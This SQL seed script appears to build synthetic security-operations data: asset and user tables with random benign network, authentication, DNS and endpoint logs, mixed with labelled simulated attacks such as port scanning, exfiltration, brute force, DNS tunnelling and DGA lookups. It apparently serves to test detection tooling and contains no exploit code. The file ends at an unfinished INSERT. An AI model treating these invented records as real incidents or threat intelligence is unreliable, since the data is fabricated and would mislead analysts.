-- =============================================================================
-- SOC Agentic Platform — Production-Grade Sample Data (OCSF-aligned)
-- =============================================================================
-- Tables: assets, users, network_activity, auth_logs, dns_activity,
--         endpoint_events, alerts
-- Includes embedded attack scenarios: brute-force, port scan, data exfil,
-- DNS tunneling, lateral movement, privilege escalation
-- =============================================================================


-- =====================================================================
-- 1. ASSET INVENTORY
-- =====================================================================
CREATE TABLE assets (
    asset_id SERIAL PRIMARY KEY,
    hostname VARCHAR(100) NOT NULL,
    ip_address VARCHAR(50) NOT NULL,
    mac_address VARCHAR(20),
    asset_type VARCHAR(30) NOT NULL,       -- server, workstation, network_device, cloud_vm
    os VARCHAR(80),
    department VARCHAR(60),
    owner VARCHAR(100),
    criticality VARCHAR(10) NOT NULL,      -- low, medium, high, critical
    location VARCHAR(80),
    is_active BOOLEAN DEFAULT TRUE,
    first_seen TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    last_seen TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

INSERT INTO assets (hostname, ip_address, mac_address, asset_type, os, department, owner, criticality, location, is_active, first_seen, last_seen) VALUES
-- Domain controllers & critical infra
('DC-PRIMARY',     '10.0.1.10',  '00:1A:2B:3C:4D:01', 'server',         'Windows Server 2022',    'IT Infrastructure', 'it-ops',       'critical', 'DC-HCM-1',    TRUE,  NOW() - interval '365 days', NOW()),
('DC-SECONDARY',   '10.0.1.11',  '00:1A:2B:3C:4D:02', 'server',         'Windows Server 2022',    'IT Infrastructure', 'it-ops',       'critical', 'DC-HN-1',     TRUE,  NOW() - interval '365 days', NOW()),
('SIEM-COLLECTOR', '10.0.1.20',  '00:1A:2B:3C:4D:03', 'server',         'Ubuntu 22.04 LTS',       'Security',          'soc-team',     'critical', 'DC-HCM-1',    TRUE,  NOW() - interval '300 days', NOW()),
('DB-PROD-01',     '10.0.2.10',  '00:1A:2B:3C:4D:04', 'server',         'Oracle Linux 8',         'Database',          'dba-team',     'critical', 'DC-HCM-1',    TRUE,  NOW() - interval '200 days', NOW()),
('DB-PROD-02',     '10.0.2.11',  '00:1A:2B:3C:4D:05', 'server',         'Oracle Linux 8',         'Database',          'dba-team',     'critical', 'DC-HN-1',     TRUE,  NOW() - interval '200 days', NOW()),
-- App servers
('APP-WEB-01',     '10.0.3.10',  '00:1A:2B:3C:4D:06', 'server',         'RHEL 9',                 'Engineering',       'dev-team',     'high',     'DC-HCM-1',    TRUE,  NOW() - interval '180 days', NOW()),
('APP-WEB-02',     '10.0.3.11',  '00:1A:2B:3C:4D:07', 'server',         'RHEL 9',                 'Engineering',       'dev-team',     'high',     'DC-HN-1',     TRUE,  NOW() - interval '180 days', NOW()),
('APP-API-01',     '10.0.3.20',  '00:1A:2B:3C:4D:08', 'server',         'Ubuntu 22.04 LTS',       'Engineering',       'dev-team',     'high',     'DC-HCM-1',    TRUE,  NOW() - interval '150 days', NOW()),
-- Network devices
('FW-EDGE-01',     '10.0.0.1',   '00:1A:2B:3C:4D:09', 'network_device', 'Palo Alto PAN-OS 11.1',  'IT Infrastructure', 'net-ops',      'critical', 'DC-HCM-1',    TRUE,  NOW() - interval '365 days', NOW()),
('FW-EDGE-02',     '10.0.0.2',   '00:1A:2B:3C:4D:0A', 'network_device', 'Palo Alto PAN-OS 11.1',  'IT Infrastructure', 'net-ops',      'critical', 'DC-HN-1',     TRUE,  NOW() - interval '365 days', NOW()),
('SW-CORE-01',     '10.0.0.10',  '00:1A:2B:3C:4D:0B', 'network_device', 'Cisco IOS-XE 17.9',      'IT Infrastructure', 'net-ops',      'high',     'DC-HCM-1',    TRUE,  NOW() - interval '365 days', NOW()),
('PROXY-01',       '10.0.0.20',  '00:1A:2B:3C:4D:0C', 'network_device', 'Squid 5.7',              'IT Infrastructure', 'net-ops',      'high',     'DC-HCM-1',    TRUE,  NOW() - interval '300 days', NOW()),
-- Workstations
('WS-SOC-ANALYST1','10.10.1.101','00:1A:2B:3C:4D:10', 'workstation',    'Windows 11 Enterprise',   'Security',          'nguyen.van.a', 'medium',   'Office-HCM',  TRUE,  NOW() - interval '200 days', NOW()),
('WS-SOC-ANALYST2','10.10.1.102','00:1A:2B:3C:4D:11', 'workstation',    'Windows 11 Enterprise',   'Security',          'tran.thi.b',   'medium',   'Office-HCM',  TRUE,  NOW() - interval '200 days', NOW()),
('WS-DEV-01',      '10.10.2.101','00:1A:2B:3C:4D:12', 'workstation',    'macOS Sonoma 14.4',       'Engineering',       'le.van.c',     'medium',   'Office-HCM',  TRUE,  NOW() - interval '150 days', NOW()),
('WS-DEV-02',      '10.10.2.102','00:1A:2B:3C:4D:13', 'workstation',    'Ubuntu 24.04 LTS',        'Engineering',       'pham.duc.d',   'medium',   'Office-HN',   TRUE,  NOW() - interval '150 days', NOW()),
('WS-FIN-01',      '10.10.3.101','00:1A:2B:3C:4D:14', 'workstation',    'Windows 11 Enterprise',   'Finance',           'hoang.thi.e',  'medium',   'Office-HCM',  TRUE,  NOW() - interval '180 days', NOW()),
('WS-HR-01',       '10.10.4.101','00:1A:2B:3C:4D:15', 'workstation',    'Windows 11 Enterprise',   'HR',                'vu.minh.f',    'medium',   'Office-HN',   TRUE,  NOW() - interval '180 days', NOW()),
('WS-EXEC-01',     '10.10.5.101','00:1A:2B:3C:4D:16', 'workstation',    'macOS Sonoma 14.4',       'Executive',         'do.quang.g',   'high',     'Office-HCM',  TRUE,  NOW() - interval '100 days', NOW()),
-- Cloud VMs
('CLOUD-K8S-NODE1','10.100.1.10','00:1A:2B:3C:4D:20', 'cloud_vm',       'Amazon Linux 2023',       'Engineering',       'dev-team',     'high',     'AWS-APSE1',   TRUE,  NOW() - interval '90 days',  NOW()),
('CLOUD-K8S-NODE2','10.100.1.11','00:1A:2B:3C:4D:21', 'cloud_vm',       'Amazon Linux 2023',       'Engineering',       'dev-team',     'high',     'AWS-APSE1',   TRUE,  NOW() - interval '90 days',  NOW()),
('CLOUD-JUMPBOX',  '10.100.0.10','00:1A:2B:3C:4D:22', 'cloud_vm',       'Ubuntu 22.04 LTS',        'IT Infrastructure', 'it-ops',       'high',     'AWS-APSE1',   TRUE,  NOW() - interval '90 days',  NOW());


-- =====================================================================
-- 2. USER DIRECTORY
-- =====================================================================
CREATE TABLE users (
    user_id SERIAL PRIMARY KEY,
    user_name VARCHAR(50) NOT NULL UNIQUE,
    full_name VARCHAR(120),
    email VARCHAR(150),
    department VARCHAR(60),
    title VARCHAR(100),
    role VARCHAR(30) NOT NULL,             -- admin, analyst, developer, user, service_account
    is_privileged BOOLEAN DEFAULT FALSE,
    is_active BOOLEAN DEFAULT TRUE,
    manager VARCHAR(50),
    last_login TIMESTAMP,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

INSERT INTO users (user_name, full_name, email, department, title, role, is_privileged, is_active, manager, last_login, created_at) VALUES
-- IT / Security privileged accounts
('nguyen.van.a',  'Nguyễn Văn A',   'nguyen.van.a@corp.local',  'Security',          'SOC Analyst L2',        'analyst',         TRUE,  TRUE,  'tran.thi.b',   NOW() - interval '1 hour',   NOW() - interval '365 days'),
('tran.thi.b',    'Trần Thị B',     'tran.thi.b@corp.local',    'Security',          'SOC Team Lead',         'admin',           TRUE,  TRUE,  NULL,            NOW() - interval '30 min',   NOW() - interval '400 days'),
('le.van.c',      'Lê Văn C',       'le.van.c@corp.local',      'Engineering',       'Senior Developer',      'developer',       FALSE, TRUE,  'pham.duc.d',    NOW() - interval '2 hours',  NOW() - interval '300 days'),
('pham.duc.d',    'Phạm Đức D',     'pham.duc.d@corp.local',    'Engineering',       'Engineering Manager',   'developer',       FALSE, TRUE,  NULL,            NOW() - interval '3 hours',  NOW() - interval '350 days'),
('hoang.thi.e',   'Hoàng Thị E',    'hoang.thi.e@corp.local',   'Finance',           'Financial Analyst',     'user',            FALSE, TRUE,  'do.quang.g',    NOW() - interval '4 hours',  NOW() - interval '250 days'),
('vu.minh.f',     'Vũ Minh F',      'vu.minh.f@corp.local',     'HR',                'HR Specialist',         'user',            FALSE, TRUE,  'do.quang.g',    NOW() - interval '5 hours',  NOW() - interval '250 days'),
('do.quang.g',    'Đỗ Quang G',     'do.quang.g@corp.local',    'Executive',         'CTO',                   'admin',           TRUE,  TRUE,  NULL,            NOW() - interval '1 day',    NOW() - interval '500 days'),
-- Service accounts
('svc_backup',    'Backup Service',  NULL,                        'IT Infrastructure', 'Automated Backup',      'service_account', TRUE,  TRUE,  'tran.thi.b',    NOW() - interval '6 hours',  NOW() - interval '365 days'),
('svc_monitoring','Monitoring Svc',  NULL,                        'IT Infrastructure', 'Infra Monitoring',      'service_account', FALSE, TRUE,  'tran.thi.b',    NOW() - interval '5 min',    NOW() - interval '365 days'),
('svc_deploy',    'Deploy Service',  NULL,                        'Engineering',       'CI/CD Pipeline',        'service_account', TRUE,  TRUE,  'pham.duc.d',    NOW() - interval '30 min',   NOW() - interval '200 days'),
-- Regular users
('bui.hong.h',    'Bùi Hồng H',     'bui.hong.h@corp.local',    'Marketing',         'Marketing Manager',     'user',            FALSE, TRUE,  'do.quang.g',    NOW() - interval '8 hours',  NOW() - interval '180 days'),
('ngo.thanh.i',   'Ngô Thanh I',    'ngo.thanh.i@corp.local',   'Engineering',       'Junior Developer',      'developer',       FALSE, TRUE,  'pham.duc.d',    NOW() - interval '3 hours',  NOW() - interval '90 days'),
('dang.van.k',    'Đặng Văn K',     'dang.van.k@corp.local',    'IT Infrastructure', 'System Administrator',  'admin',           TRUE,  TRUE,  'tran.thi.b',    NOW() - interval '2 hours',  NOW() - interval '200 days'),
-- Inactive / former employee
('vo.thi.l',      'Võ Thị L',       'vo.thi.l@corp.local',      'Engineering',       'Former Developer',      'developer',       FALSE, FALSE, 'pham.duc.d',    NOW() - interval '60 days',  NOW() - interval '400 days'),
-- Shared / test accounts (policy violation)
('admin',         'Built-in Admin',  NULL,                        'IT Infrastructure', 'Built-in',              'admin',           TRUE,  TRUE,  NULL,            NOW() - interval '12 hours', NOW() - interval '500 days'),
('root',          'Root Account',    NULL,                        'IT Infrastructure', 'Built-in',              'admin',           TRUE,  TRUE,  NULL,            NOW() - interval '2 days',   NOW() - interval '500 days'),
('test_user',     'Test Account',    NULL,                        'Engineering',       'Test',                  'user',            FALSE, TRUE,  NULL,            NOW() - interval '10 days',  NOW() - interval '100 days');


-- =====================================================================
-- 3. NETWORK ACTIVITY (Firewall / IDS / Flow Logs — OCSF Network Activity)
-- =====================================================================
CREATE TABLE network_activity (
    log_id SERIAL PRIMARY KEY,
    timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    src_ip VARCHAR(50) NOT NULL,
    src_port INT,
    dst_ip VARCHAR(50) NOT NULL,
    dst_port INT,
    protocol VARCHAR(10) NOT NULL,          -- TCP, UDP, ICMP
    action VARCHAR(20) NOT NULL,            -- ALLOW, DENY, DROP, RESET
    bytes_in BIGINT DEFAULT 0,
    bytes_out BIGINT DEFAULT 0,
    packets INT DEFAULT 1,
    duration_ms INT DEFAULT 0,
    src_zone VARCHAR(30),                   -- internal, dmz, external, vpn
    dst_zone VARCHAR(30),
    rule_name VARCHAR(80),
    device_name VARCHAR(100),
    severity VARCHAR(10) DEFAULT 'info',    -- info, low, medium, high, critical
    session_id VARCHAR(40),
    app_protocol VARCHAR(30),               -- HTTP, HTTPS, SSH, DNS, SMB, RDP, FTP, SMTP
    geo_src_country VARCHAR(5),
    geo_dst_country VARCHAR(5)
);

-- === Normal corporate traffic (bulk) ===
INSERT INTO network_activity (timestamp, src_ip, src_port, dst_ip, dst_port, protocol, action, bytes_in, bytes_out, packets, duration_ms, src_zone, dst_zone, rule_name, device_name, severity, session_id, app_protocol, geo_src_country, geo_dst_country)
SELECT
    NOW() - (random() * interval '30 days'),
    '10.10.' || trunc(random()*5+1)::int || '.' || trunc(random()*200+1)::int,
    trunc(random()*60000+1024)::int,
    CASE
        WHEN random() < 0.4 THEN '10.0.' || trunc(random()*5+1)::int || '.' || trunc(random()*30+1)::int     -- internal server
        WHEN random() < 0.7 THEN '172.217.' || trunc(random()*255)::int || '.' || trunc(random()*255)::int    -- google
        WHEN random() < 0.85 THEN '13.107.' || trunc(random()*255)::int || '.' || trunc(random()*255)::int    -- microsoft
        ELSE trunc(random()*223+1)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255+1)::int
    END,
    (ARRAY[80,443,8080,8443,3306,5432,22,53,389,636,445,3389,25,587,993,143])[floor(random()*16+1)],
    CASE WHEN random() > 0.15 THEN 'TCP' WHEN random() > 0.5 THEN 'UDP' ELSE 'ICMP' END,
    CASE WHEN random() > 0.08 THEN 'ALLOW' WHEN random() > 0.3 THEN 'DENY' ELSE 'DROP' END,
    trunc(random()*500000+100)::bigint,
    trunc(random()*2000000+50)::bigint,
    trunc(random()*500+1)::int,
    trunc(random()*120000)::int,
    'internal',
    CASE WHEN random() < 0.4 THEN 'internal' WHEN random() < 0.6 THEN 'dmz' ELSE 'external' END,
    (ARRAY['allow-web-outbound','allow-internal','allow-dns','corp-default','allow-mail','allow-vpn','deny-default'])[floor(random()*7+1)],
    (ARRAY['FW-EDGE-01','FW-EDGE-02','SW-CORE-01'])[floor(random()*3+1)],
    'info',
    'sess-' || md5(random()::text),
    (ARRAY['HTTP','HTTPS','SSH','DNS','SMB','RDP','SMTP','IMAP',NULL])[floor(random()*9+1)],
    'VN',
    CASE WHEN random() < 0.4 THEN 'VN' WHEN random() < 0.6 THEN 'US' WHEN random() < 0.75 THEN 'SG' WHEN random() < 0.85 THEN 'JP' ELSE (ARRAY['CN','RU','KR','DE','IN'])[floor(random()*5+1)] END
FROM generate_series(1, 8000);

-- === ATTACK: Port scan from external IP ===
INSERT INTO network_activity (timestamp, src_ip, src_port, dst_ip, dst_port, protocol, action, bytes_in, bytes_out, packets, duration_ms, src_zone, dst_zone, rule_name, device_name, severity, session_id, app_protocol, geo_src_country, geo_dst_country)
SELECT
    NOW() - interval '2 days' + (s * interval '200 milliseconds'),
    '45.33.32.156',
    trunc(random()*60000+1024)::int,
    '10.0.3.10',
    s,
    'TCP',
    CASE WHEN s IN (22,80,443,3389,8080) THEN 'ALLOW' ELSE 'DENY' END,
    66,
    0,
    1,
    trunc(random()*50)::int,
    'external',
    'dmz',
    CASE WHEN s IN (22,80,443,3389,8080) THEN 'allow-web-inbound' ELSE 'deny-default' END,
    'FW-EDGE-01',
    'high',
    'sess-scan-' || s,
    NULL,
    'US',
    'VN'
FROM generate_series(1, 1024) AS s;

-- === ATTACK: Data exfiltration — large outbound transfer at 3 AM ===
INSERT INTO network_activity (timestamp, src_ip, src_port, dst_ip, dst_port, protocol, action, bytes_in, bytes_out, packets, duration_ms, src_zone, dst_zone, rule_name, device_name, severity, session_id, app_protocol, geo_src_country, geo_dst_country)
SELECT
    (NOW() - interval '5 days')::date + interval '3 hours' + (s * interval '10 seconds'),
    '10.0.2.10',
    trunc(random()*60000+1024)::int,
    '185.220.101.33',
    443,
    'TCP',
    'ALLOW',
    500,
    trunc(random()*50000000+10000000)::bigint,
    trunc(random()*10000+5000)::int,
    trunc(random()*30000+10000)::int,
    'internal',
    'external',
    'allow-web-outbound',
    'FW-EDGE-01',
    'critical',
    'sess-exfil-' || s,
    'HTTPS',
    'VN',
    'RU'
FROM generate_series(1, 50) AS s;

-- === ATTACK: Lateral movement — internal host hopping ===
INSERT INTO network_activity (timestamp, src_ip, src_port, dst_ip, dst_port, protocol, action, bytes_in, bytes_out, packets, duration_ms, src_zone, dst_zone, rule_name, device_name, severity, session_id, app_protocol, geo_src_country, geo_dst_country)
SELECT
    NOW() - interval '3 days' + (s * interval '5 minutes'),
    '10.10.2.102',
    trunc(random()*60000+1024)::int,
    (ARRAY['10.0.1.10','10.0.1.11','10.0.2.10','10.0.2.11','10.0.3.10','10.0.3.11','10.0.3.20','10.10.1.101','10.10.3.101','10.10.5.101'])[floor(random()*10+1)],
    (ARRAY[445, 3389, 22, 5985, 135])[floor(random()*5+1)],
    'TCP',
    CASE WHEN random() > 0.3 THEN 'ALLOW' ELSE 'DENY' END,
    trunc(random()*5000+100)::bigint,
    trunc(random()*5000+100)::bigint,
    trunc(random()*20+1)::int,
    trunc(random()*5000)::int,
    'internal',
    'internal',
    'allow-internal',
    'SW-CORE-01',
    'medium',
    'sess-lat-' || s,
    (ARRAY['SMB','RDP','SSH','WinRM'])[floor(random()*4+1)],
    'VN',
    'VN'
FROM generate_series(1, 200) AS s;

-- === VPN connections from unusual geo ===
INSERT INTO network_activity (timestamp, src_ip, src_port, dst_ip, dst_port, protocol, action, bytes_in, bytes_out, packets, duration_ms, src_zone, dst_zone, rule_name, device_name, severity, session_id, app_protocol, geo_src_country, geo_dst_country)
SELECT
    NOW() - (random() * interval '7 days'),
    (ARRAY['103.45.67.89','91.108.56.78','178.62.199.44'])[floor(random()*3+1)],
    trunc(random()*60000+1024)::int,
    '10.0.0.1',
    443,
    'TCP',
    'ALLOW',
    trunc(random()*100000+1000)::bigint,
    trunc(random()*100000+1000)::bigint,
    trunc(random()*500+10)::int,
    trunc(random()*3600000)::int,
    'vpn',
    'internal',
    'allow-vpn',
    'FW-EDGE-01',
    'medium',
    'sess-vpn-' || s,
    'HTTPS',
    (ARRAY['CN','RU','KP'])[floor(random()*3+1)],
    'VN'
FROM generate_series(1, 30) AS s;


-- =====================================================================
-- 4. AUTHENTICATION LOGS (OCSF Authentication)
-- =====================================================================
CREATE TABLE auth_logs (
    auth_id SERIAL PRIMARY KEY,
    timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    user_name VARCHAR(100) NOT NULL,
    status VARCHAR(20) NOT NULL,            -- SUCCESS, FAILED, LOCKED, EXPIRED, MFA_REQUIRED
    src_ip VARCHAR(50),
    auth_method VARCHAR(30),                -- password, sso, certificate, api_key, mfa_totp, mfa_push
    service VARCHAR(50),                    -- ad_ldap, vpn, ssh, rdp, web_app, aws_console, email, database
    device_type VARCHAR(30),                -- workstation, mobile, server, unknown
    user_agent VARCHAR(255),
    mfa_used BOOLEAN DEFAULT FALSE,
    failure_reason VARCHAR(100),
    session_id VARCHAR(40),
    dst_host VARCHAR(100),
    risk_score NUMERIC(4,1) DEFAULT 0.0     -- 0.0 - 100.0
);

-- === Normal auth traffic (bulk) ===
INSERT INTO auth_logs (timestamp, user_name, status, src_ip, auth_method, service, device_type, user_agent, mfa_used, failure_reason, session_id, dst_host, risk_score)
SELECT
    NOW() - (random() * interval '30 days'),
    (ARRAY['nguyen.van.a','tran.thi.b','le.van.c','pham.duc.d','hoang.thi.e','vu.minh.f','do.quang.g','bui.hong.h','ngo.thanh.i','dang.van.k','svc_backup','svc_monitoring','svc_deploy'])[floor(random()*13+1)],
    CASE WHEN random() > 0.92 THEN 'FAILED' WHEN random() > 0.98 THEN 'LOCKED' ELSE 'SUCCESS' END,
    '10.10.' || trunc(random()*5+1)::int || '.' || trunc(random()*200+1)::int,
    (ARRAY['password','sso','certificate','mfa_totp','mfa_push'])[floor(random()*5+1)],
    (ARRAY['ad_ldap','vpn','ssh','rdp','web_app','aws_console','email','database'])[floor(random()*8+1)],
    (ARRAY['workstation','mobile','server'])[floor(random()*3+1)],
    (ARRAY[
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1',
        'okhttp/4.12.0',
        'python-requests/2.31.0',
        NULL
    ])[floor(random()*5+1)],
    CASE WHEN random() > 0.4 THEN TRUE ELSE FALSE END,
    NULL,
    'auth-' || md5(random()::text),
    (ARRAY['DC-PRIMARY','DC-SECONDARY','APP-WEB-01','APP-API-01','CLOUD-JUMPBOX','DB-PROD-01'])[floor(random()*6+1)],
    trunc(random()*30)::numeric(4,1)
FROM generate_series(1, 8000);

-- === ATTACK: Brute-force against admin account ===
INSERT INTO auth_logs (timestamp, user_name, status, src_ip, auth_method, service, device_type, user_agent, mfa_used, failure_reason, session_id, dst_host, risk_score)
SELECT
    NOW() - interval '1 day' + (s * interval '3 seconds'),
    'admin',
    CASE WHEN s < 295 THEN 'FAILED' ELSE 'SUCCESS' END,
    '185.220.101.33',
    'password',
    'ssh',
    'unknown',
    'libssh2/1.10.0',
    FALSE,
    CASE WHEN s < 295 THEN (ARRAY['invalid_password','invalid_password','invalid_password','account_throttled'])[floor(random()*4+1)] ELSE NULL END,
    'auth-brute-' || s,
    'APP-WEB-01',
    CASE WHEN s < 295 THEN 85.0 ELSE 95.0 END
FROM generate_series(1, 300) AS s;

-- === ATTACK: Credential stuffing with multiple users ===
INSERT INTO auth_logs (timestamp, user_name, status, src_ip, auth_method, service, device_type, user_agent, mfa_used, failure_reason, session_id, dst_host, risk_score)
SELECT
    NOW() - interval '4 days' + (s * interval '2 seconds'),
    (ARRAY['admin','root','nguyen.van.a','tran.thi.b','le.van.c','test_user','hoang.thi.e','svc_backup'])[floor(random()*8+1)],
    'FAILED',
    '91.108.56.' || trunc(random()*10+70)::int,
    'password',
    'web_app',
    'unknown',
    'python-requests/2.28.0',
    FALSE,
    'invalid_password',
    'auth-stuff-' || s,
    'APP-WEB-01',
    75.0
FROM generate_series(1, 500) AS s;

-- === ATTACK: Privilege escalation — former employee account re-activated ===
INSERT INTO auth_logs (timestamp, user_name, status, src_ip, auth_method, service, device_type, user_agent, mfa_used, failure_reason, session_id, dst_host, risk_score)
SELECT
    NOW() - interval '2 days' + (s * interval '30 minutes'),
    'vo.thi.l',
    'SUCCESS',
    '103.45.67.89',
    CASE WHEN s <= 2 THEN 'password' ELSE 'sso' END,
    (ARRAY['vpn','aws_console','ssh','database'])[floor(random()*4+1)],
    'unknown',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
    FALSE,
    NULL,
    'auth-privesc-' || s,
    (ARRAY['CLOUD-JUMPBOX','DB-PROD-01','DC-PRIMARY'])[floor(random()*3+1)],
    90.0
FROM generate_series(1, 20) AS s;

-- === Impossible travel: same user from VN and CN within minutes ===
INSERT INTO auth_logs (timestamp, user_name, status, src_ip, auth_method, service, device_type, user_agent, mfa_used, failure_reason, session_id, dst_host, risk_score)
VALUES
    (NOW() - interval '6 hours',       'do.quang.g', 'SUCCESS', '10.10.5.101',  'mfa_push',  'aws_console', 'workstation', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4)', TRUE, NULL, 'auth-travel-1', 'CLOUD-JUMPBOX', 15.0),
    (NOW() - interval '5 hours 50 min','do.quang.g', 'SUCCESS', '103.45.67.89', 'password',  'aws_console', 'unknown',     'Mozilla/5.0 (Windows NT 10.0)',                FALSE, NULL, 'auth-travel-2', 'CLOUD-JUMPBOX', 92.0);


-- =====================================================================
-- 5. DNS ACTIVITY
-- =====================================================================
CREATE TABLE dns_activity (
    dns_id SERIAL PRIMARY KEY,
    timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    src_ip VARCHAR(50) NOT NULL,
    query_name VARCHAR(255) NOT NULL,
    query_type VARCHAR(10) NOT NULL,        -- A, AAAA, CNAME, MX, TXT, PTR, SRV, NS
    response_code VARCHAR(20) NOT NULL,     -- NOERROR, NXDOMAIN, SERVFAIL, REFUSED
    resolved_ip VARCHAR(50),
    ttl INT,
    device_name VARCHAR(100),
    is_blocked BOOLEAN DEFAULT FALSE,
    threat_category VARCHAR(50)             -- NULL, malware, phishing, c2, cryptomining, dga
);

-- === Normal DNS (bulk) ===
INSERT INTO dns_activity (timestamp, src_ip, query_name, query_type, response_code, resolved_ip, ttl, device_name, is_blocked, threat_category)
SELECT
    NOW() - (random() * interval '30 days'),
    '10.' || trunc(random()*200+1)::int || '.' || trunc(random()*5+1)::int || '.' || trunc(random()*200+1)::int,
    (ARRAY[
        'google.com','www.google.com','accounts.google.com','drive.google.com',
        'microsoft.com','login.microsoftonline.com','outlook.office365.com','teams.microsoft.com',
        'github.com','api.github.com',
        'amazonaws.com','s3.ap-southeast-1.amazonaws.com','ec2.ap-southeast-1.amazonaws.com',
        'corp.local','dc-primary.corp.local','mail.corp.local','intranet.corp.local',
        'slack.com','app.slack.com',
        'zoom.us','cdn.jsdelivr.net','fonts.googleapis.com','cloudflare.com'
    ])[floor(random()*23+1)],
    CASE WHEN random() > 0.85 THEN (ARRAY['AAAA','MX','TXT','CNAME','PTR'])[floor(random()*5+1)] ELSE 'A' END,
    CASE WHEN random() > 0.95 THEN 'NXDOMAIN' ELSE 'NOERROR' END,
    trunc(random()*223+1)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255)::int || '.' || trunc(random()*255+1)::int,
    trunc(random()*86400+60)::int,
    (ARRAY['FW-EDGE-01','PROXY-01'])[floor(random()*2+1)],
    FALSE,
    NULL
FROM generate_series(1, 10000);

-- === ATTACK: DNS tunneling — very long subdomain queries ===
INSERT INTO dns_activity (timestamp, src_ip, query_name, query_type, response_code, resolved_ip, ttl, device_name, is_blocked, threat_category)
SELECT
    NOW() - interval '3 days' + (s * interval '5 seconds'),
    '10.10.2.102',
    md5(random()::text) || '.' || md5(random()::text) || '.data.evil-tunnel.xyz',
    'TXT',
    'NOERROR',
    '198.51.100.1',
    60,
    'FW-EDGE-01',
    FALSE,
    NULL
FROM generate_series(1, 500) AS s;

-- === ATTACK: DGA (Domain Generation Algorithm) pattern ===
INSERT INTO dns_activity (timestamp, src_ip, query_name, query_type, response_code, resolved_ip, ttl, device_name, is_blocked, threat_category)
SELECT
    NOW() - interval '1 day' + (s * interval '30 seconds'),
    '10.10.3.101',
    substr(md5(random()::text), 1, 12) || '.com',
    'A',
    CASE WHEN random() > 0.3 THEN 'NXDOMAIN' ELSE 'NOERROR' END,
    CASE WHEN random() > 0.3 THEN NULL ELSE '198.51.100.' || trunc(random()*255+1)::int END,
    300,
    'FW-EDGE-01',
    CASE WHEN random() > 0.7 THEN TRUE ELSE FALSE END,
    'dga'
FROM generate_series(1, 300) AS s;

-- === Known malicious domain lookups ===
INSERT INTO dns_activity (timestamp, src_ip, query_name, query_type, response_code, resolved_ip, ttl, device_name, is_blocked, threat_category) VALUES
    (NOW() - interval '2 days 3 hours', '10.10.2.102', 'malware-payload.evil.ru',     'A', 'NOERROR', '185.220.101.33', 300, 'FW-EDGE-01', TRUE,  'malware'),
    (NOW() - interval '2 days 2 hours', '10.10.2.102', 'c2-callback.darknet.xyz',     'A', 'NOERROR', '198.51.100.55',  60,  'FW-EDGE-01', TRUE,  'c2'),
    (NOW() - interval '4 days 1 hour',  '10.10.3.101', 'login-secure-update.phish.tk', 'A', 'NOERROR', '203.0.113.99',   120, 'FW-EDGE-01', FALSE, 'phishing'),
    (NOW() - interval '1 day 5 hours',  '10.10.1.101', 'crypto-pool.minexmr.com',     'A', 'NOERROR', '104.18.22.33',   3600,'FW-EDGE-01', TRUE,  'cryptomining');


-- =====================================================================
-- 6. ENDPOINT EVENTS (EDR / Host-based Detection)
-- =====================================================================
CREATE TABLE endpoint_events (
    event_id SERIAL PRIMARY KEY,
    timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    hostname VARCHAR(100) NOT NULL,
    event_type VARCHAR(30) NOT NULL,        -- process_start, file_create, file_modify, file_delete, registry_modify, network_connect, user_logon, service_install, script_execute
    process_name VARCHAR(120),
    process_path VARCHAR(255),
    process_hash VARCHAR(65),               -- SHA-256
    parent_process VARCHAR(120),
    command_line VARCHAR(500),
    user_name VARCHAR(100),
    severity VARCHAR(10) DEFAULT 'info',    -- info, low, medium, high, critical
    src_ip VARCHAR(50),
    file_path VARCHAR(255),
    action_taken VARCHAR(30),               -- allowed, blocked, quarantined, killed
    detection_name VARCHAR(120),
    mitre_tactic VARCHAR(50),
    mitre_technique VARCHAR(20)
);

-- === Normal endpoint telemetry (bulk) ===
INSERT INTO endpoint_events (timestamp, hostname, event_type, process_name, process_path, process_hash, parent_process, command_line, user_name, severity, src_ip, file_path, action_taken, detection_name, mitre_tactic, mitre_technique)
SELECT
    NOW() - (random() * interval '30 days'),
    (ARRAY['WS-SOC-ANALYST1','WS-SOC-ANALYST2','WS-DEV-01','WS-DEV-02','WS-FIN-01','WS-HR-01','WS-EXEC-01','APP-WEB-01','APP-WEB-02','APP-API-01','DB-PROD-01','CLOUD-K8S-NODE1'])[floor(random()*12+1)],
    (ARRAY['process_start','file_create','file_modify','network_connect','user_logon','registry_modify'])[floor(random()*6+1)],
    (ARRAY['chrome.exe','code.exe','outlook.exe','explorer.exe','svchost.exe','java.exe','python3','node','nginx','postgres','docker','teams.exe','slack.exe','cmd.exe'])[floor(random()*14+1)],
    NULL,
    md5(random()::text) || md5(random()::text),
    (ARRAY['explorer.exe','svchost.exe','systemd','init','bash','cmd.exe'])[floor(random()*6+1)],
    NULL,
    (ARRAY['nguyen.van.a','tran.thi.b','le.van.c','pham.duc.d','hoang.thi.e','vu.minh.f','SYSTEM','root'])[floor(random()*8+1)],
    'info',
    '10.10.' || trunc(random()*5+1)::int || '.' || trunc(random()*200+1)::int,
    NULL,
    'allowed',
    NULL,
    NULL,
    NULL
FROM generate_series(1, 5000);

-- === ATTACK: Suspicious PowerShell & living-off-the-land ===
INSERT INTO endpoint_events (timestamp, hostname, event_type, process_name, process_path, process_hash, parent_process, command_line, user_name, severity, src_ip, file_path, action_taken, detection_name, mitre_tactic, mitre_technique) VALUES
